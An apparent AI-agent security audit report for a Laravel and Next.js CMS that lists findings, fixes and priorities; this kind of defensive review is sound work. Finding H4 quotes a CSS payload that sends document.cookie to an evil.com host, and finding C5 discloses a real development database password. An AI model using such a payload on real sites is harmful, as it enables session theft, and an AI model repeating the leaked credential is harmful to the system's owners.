# Web CMS Pre-Production Audit Report

**Date:** 2026-05-09
**Auditor:** Hermes Agent
**Scope:** Full-stack security + bug audit (Backend, Frontend, Infrastructure)
**Status:** DISCOVERY COMPLETE — Fixing in progress

---

## EXECUTIVE SUMMARY

| Severity | Count |
|----------|-------|
| CRITICAL | 5 |
| HIGH | 9 |
| MEDIUM | 18 |
| LOW | 7 |
| **TOTAL** | **39** |

---

## CRITICAL Findings (Must Fix Before Deploy)

### C1: Backend — API Signature Bypass
**File:** `backend/app/Http/Middleware/ValidateApiSignature.php:27-34`
**Issue:** Signature middleware skips validation entirely if `API_SHARED_SECRET` is not configured. If env var is missing/cleared in production, public endpoints become unauthenticated.
**Fix:** Require `API_SHARED_SECRET` in production, fail 500 if absent.

### C2: Backend — Privilege Escalation via Mass Assignment
**File:** `backend/app/Models/User.php:46`
**Issue:** `role` is in `$fillable`. A `staff_humas` user with API access could escalate to `admin_it` via mass assignment.
**Fix:** Remove `role` from `$fillable`.

### C3: Frontend — Missing Content Security Policy
**File:** `frontend/next.config.ts`
**Issue:** No CSP headers configured. Enables XSS execution, data exfiltration.
**Fix:** Add CSP header configuration to next.config.ts.

### C4: Backend — Debug Mode in Production
**File:** `backend/.env` (dev machine)
**Issue:** `APP_DEBUG=true` leaks stack traces, config, env vars.
**Fix:** `APP_DEBUG=false` + `APP_ENV=production` mandatory in production .env.

### C5: Backend — Hardcoded Weak DB Password
**File:** `backend/.env` (dev machine)
**Issue:** `DB_PASSWORD=fendy123` — trivial credential.
**Fix:** Generate strong password: `php artisan key:generate --show` style entropy.

---

## HIGH Findings

### H1: Backend — Tokens Never Expire
**File:** `backend/config/sanctum.php:50`
**Issue:** `expiration => null` — compromised tokens valid forever.
**Fix:** Set to `10080` (1 week) or `20160` (2 weeks).

### H2: Backend — No Login Rate Limiting
**File:** `backend/app/Http/Controllers/Api/V1/Auth/LoginController.php`
**Issue:** No max attempts, no lockout. Brute-force at 60 req/min indefinitely.
**Fix:** Add dedicated rate limiter: 5 attempts per NIP per 15 minutes.

### H3: Backend — Weak Password Policy
**File:** `backend/app/Http/Requests/Api/V1/Auth/LoginRequest.php:14-16`
**Issue:** Password validation is `['required', 'string']` only.
**Fix:** Require min 8 chars.

### H4: Frontend — CSS Injection via Sanitize-HTML
**File:** `frontend/src/lib/sanitize-html.ts:25-29`
**Issue:** `allowedStyles: { '*': { '*': [/.*/] } }` — allows CSS exfiltration (`background-image: url(https://evil.com?q=${document.cookie})`).
**Fix:** Replace with explicit allowed CSS properties list.

### H5: Backend — Session Not Encrypted by Default
**File:** `backend/config/session.php:50`
**Issue:** `encrypt => env('SESSION_ENCRYPT', false)`.
**Fix:** Default to `true`.

### H6: Backend — Session Cookies Not Forced HTTPS
**File:** `backend/config/session.php:172`
**Issue:** `secure => env('SESSION_SECURE_COOKIE')` defaults to false.
**Fix:** Default to `true` or set in production .env.

### H7: Backend — Trust All Proxies
**File:** `backend/bootstrap/app.php:27`
**Issue:** `trustProxies(at: '*')` — IP spoofing risk, bypass rate limiting.
**Fix:** Set to specific proxy IP or `trustProxies(headers: Request::HEADER_X_FORWARDED_FOR)`.

### H8: Backend — Integration Sync Not Scheduled
**File:** `backend/routes/console.php`
**Issue:** `SyncSippSchedules`, `SyncRssFeeds`, `SyncYoutubeItems` commands exist but NOT registered in scheduler. No auto-sync.
**Fix:** Add `$schedule->command()` calls for each sync command.

### H9: Backend — Menu URL No Protocol Validation
**File:** `backend/app/Http/Controllers/Api/V1/Admin/MenuController.php:43`
**Issue:** `url` field accepts any string — `javascript:` URIs stored, rendered in frontend = stored XSS.
**Fix:** Validate URL protocol: only `http`, `https` allowed.

---

## MEDIUM Findings

### M1: Backend — CORS All Headers Accepted
**File:** `backend/config/cors.php:10`
**Issue:** `allowed_headers => ['*']` — increases attack surface.
**Fix:** Specify exact headers needed.

### M2: Backend — API Signature Bypass (shared MEDIUM)
**File:** `backend/app/Http/Middleware/ValidateApiSignature.php` + `routes/api.php:137`
**Issue:** Public routes use `api.signature` but middleware silently skips if secret absent.
**Fix:** Same as C1.

### M3: Frontend — Missing Security Headers
**File:** `frontend/next.config.ts`
**Issue:** No `X-Frame-Options`, `X-Content-Type-Options`, `Referrer-Policy`, `Permissions-Policy`.
**Fix:** Add headers in next.config.ts.

### M4: Frontend — No middleware.ts
**File:** `frontend/src/middleware.ts` (does not exist)
**Issue:** No CSRF validation or rate limiting for Next.js API routes.
**Fix:** Create middleware.ts for rate limiting.

### M5: Frontend — Iframe Sandbox Permissive
**File:** `frontend/src/lib/sanitize-html.ts:21`
**Issue:** `sandbox` attribute allowed without enforcing restrictions.
**Fix:** Either block iframe tags entirely or whitelist specific trusted domains.

### M6: Frontend — Post Editor innerHTML
**File:** `frontend/src/components/cms/post-editor.tsx:84`
**Issue:** `return doc.body.innerHTML` — direct DOM parsing.
**Fix:** Use DOMParser instead.

### M7: Frontend — Console Leaks Sensitive Data
**File:** `frontend/src/lib/cms-admin-client.ts:43,53,66,78,140,208`
**Issue:** Multiple console.log statements leak API URLs, CSRF token prefix, full cookie contents.
**Fix:** Remove or redact sensitive data from console.log statements.

### M8: Frontend — Visitor API Error Logging
**File:** `frontend/src/app/api/visitors/route.ts:20`
**Issue:** `console.error("Visitor proxy failed", error)` — internal errors leaked.
**Fix:** Redact error details.

### M9: Frontend — YouTube Carousel rel Attribute
**File:** `frontend/src/components/youtube-carousel.tsx:66-67`
**Issue:** `target="_blank"` on separate line from `rel` attribute — verify proper attachment.
**Fix:** Ensure `rel="noopener noreferrer"` is correctly applied.

### M10: Backend — XXE Risk in XML Parsers
**Files:** `backend/app/Support/Integrations/RssSyncService.php:33`, `YoutubeSyncService.php:29`
**Issue:** `simplexml_load_string` without explicit `LIBXML_NONET` flag.
**Fix:** Add `LIBXML_NONET | LIBXML_NOCDATA` flags.

### M11: Backend — SIPP SSRF Risk
**File:** `backend/app/Support/Integrations/SippSyncService.php:14,19`
**Issue:** `sync()` accepts optional `$sourceUrl` — if admin sets malicious URL, SSRF possible.
**Fix:** Add URL allowlist validation (only configured court domain).

### M12: Backend — Unencrypted Backups
**File:** `backend/app/Console/Commands/BackupDatabase.php:17,94`
**Issue:** `.sql` files stored unencrypted in `storage/app/backups/`.
**Fix:** Document that off-server backups must be encrypted; add GPG step.

### M13: Ops — No File Permissions Guidance
**File:** `ops/DEPLOYMENT.md`
**Issue:** Missing explicit `chmod` guidance for `.env` (600), `storage/` (775), `bootstrap/cache/` (775).
**Fix:** Add file permissions section.

### M14: Ops — Weak DB Password Template
**File:** `ops/ENVIRONMENT.md:28`
**Issue:** `DB_PASSWORD=change-me` placeholder — easy to deploy unchanged.
**Fix:** Use `<generate-strong-password>` placeholder.

### M15: Ops — No Cron Failure Alerting
**File:** `ops/cron/web-cms-scheduler.cron.example`
**Issue:** Failed schedule runs log to file with no alerting.
**Fix:** Add monitoring for scheduler.log "failed" entries.

### M16: Frontend — External Font Loading
**File:** `frontend/src/app/layout.tsx`
**Issue:** Fonts from `fonts.googleapis.com` — potential CSP concern.
**Fix:** Self-host fonts or use strict `font-src` CSP directive.

### M17: Backend — SSRF in SIPP Sync URL
**File:** `backend/app/Support/Integrations/SippSyncService.php:245-248`
**Note:** `syncStatistics()` derives URL from base via `Str::replaceLast()` — correctly restricts to same host. GOOD.

### M18: Backend — Integration Sync Not Scheduled
**File:** `backend/routes/console.php:12`
**Issue:** Only `media:purge-expired-trash` is scheduled. Sync commands missing.
**Fix:** Same as H8.

---

## LOW Findings

### L1: Backend — Large Upload Limit (50MB)
**File:** `backend/app/Http/Controllers/Api/V1/Admin/UploadController.php:20,47`
**Issue:** No per-user disk quota, 50MB per file.

### L2: Backend — Preview Endpoint Information
**File:** `backend/app/Http/Controllers/Api/V1/Public/PreviewPostController.php:15`
**Issue:** Preview of published posts without auth — low risk (already published).

### L3: Backend — Fulltext Indexes SQLite-Incompatible
**File:** `backend/database/migrations/2026_03_30_100000_add_fulltext_indexes.php`
**Issue:** Uses MySQL FULLTEXT; silently skips on SQLite — acceptable.

### L4: Ops — Storage Link Race Condition
**File:** `ops/DEPLOYMENT.md:52`
**Issue:** `storage:link` only runs when missing — could fail on first deploy.

### L5: Frontend — External Resources
**File:** `frontend/src/app/layout.tsx`
**Issue:** Google Fonts CDN — acceptable for public site.

### L6: Backend — Health Endpoint Info Gathering
**File:** `backend/routes/api.php:134`
**Issue:** `/v1/health` has no rate limiting — info gathering vector. LOW risk.

### L7: Backend — CORS All Methods Accepted
**File:** `backend/config/cors.php`
**Issue:** `allowed_methods => ['*']`.

---

## INFO (Good / Already Secure)

- `composer audit` → 0 vulnerabilities ✅
- `.gitignore` excludes `.env` ✅
- Health endpoint returns only `status: ok` + `maintenance` flag ✅
- Filament admin panel properly protected with `Authenticate` + role middleware ✅
- All Filament resources use `AdminAccess` for authorization ✅
- Error handling uses `report($e)` + sanitized user-facing messages ✅
- Rate limiting on search (30/min) and visitor (10/min) endpoints ✅
- Public API uses parameterized queries (SQL injection mitigated) ✅
- Visitor tracking hashes IP with SHA-256 ✅
- Post content sanitized via Mews/Purifier ✅
- File storage uses random subdirectory via Laravel `store()` ✅
- `poweredByHeader: false` in Next.js ✅

---

## FIX PRIORITY MATRIX

| Priority | Action | Owner |
|----------|--------|-------|
| **P0** | Remove `role` from `User::$fillable` | backend |
| **P0** | Set `APP_DEBUG=false`, `APP_ENV=production` in prod | ops |
| **P0** | Set strong DB password | ops |
| **P0** | Require `API_SHARED_SECRET` or fail 500 | backend |
| **P0** | Restrict `allowedStyles` in sanitize-html.ts | frontend |
| **P0** | Add CSP headers in next.config.ts | frontend |
| P1 | Sanctum token expiration (14 days) | backend |
| P1 | Login rate limiter (5 attempts/NIP/15min) | backend |
| P1 | Min password length 8 | backend |
| P1 | Validate menu URL protocol (http/https only) | backend |
| P1 | Add security headers (X-Frame-Options, etc.) | frontend+backend |
| P1 | Add `LIBXML_NONET` to XML parsers | backend |
| P1 | Schedule integration sync commands | backend |
| P1 | Add URL allowlist for SIPP sync | backend |
| P2 | Remove console.log leaks in cms-admin-client.ts | frontend |
| P2 | Add file permissions to DEPLOYMENT.md | ops |
| P2 | Fix DB password template placeholder | ops |
| P2 | Add cron failure alerting | ops |
| P2 | Create frontend middleware.ts | frontend |
| P2 | Session encrypt + secure cookie defaults | backend |

---

## FILES AUDITED

| Component | Files Read | Lines Scanned |
|-----------|-----------|---------------|
| Backend Auth/Security | 12 files | ~2,500 lines |
| Backend Models | 8 files | ~1,200 lines |
| Backend Middleware | 5 files | ~800 lines |
| Backend Routes | 1 file | 155 lines |
| Frontend Security | 15 files | ~3,000 lines |
| Ops/Deploy | 8 files | ~1,500 lines |
| Integrations | 4 files | ~2,000 lines |
| **TOTAL** | **53 files** | **~11,000 lines** |
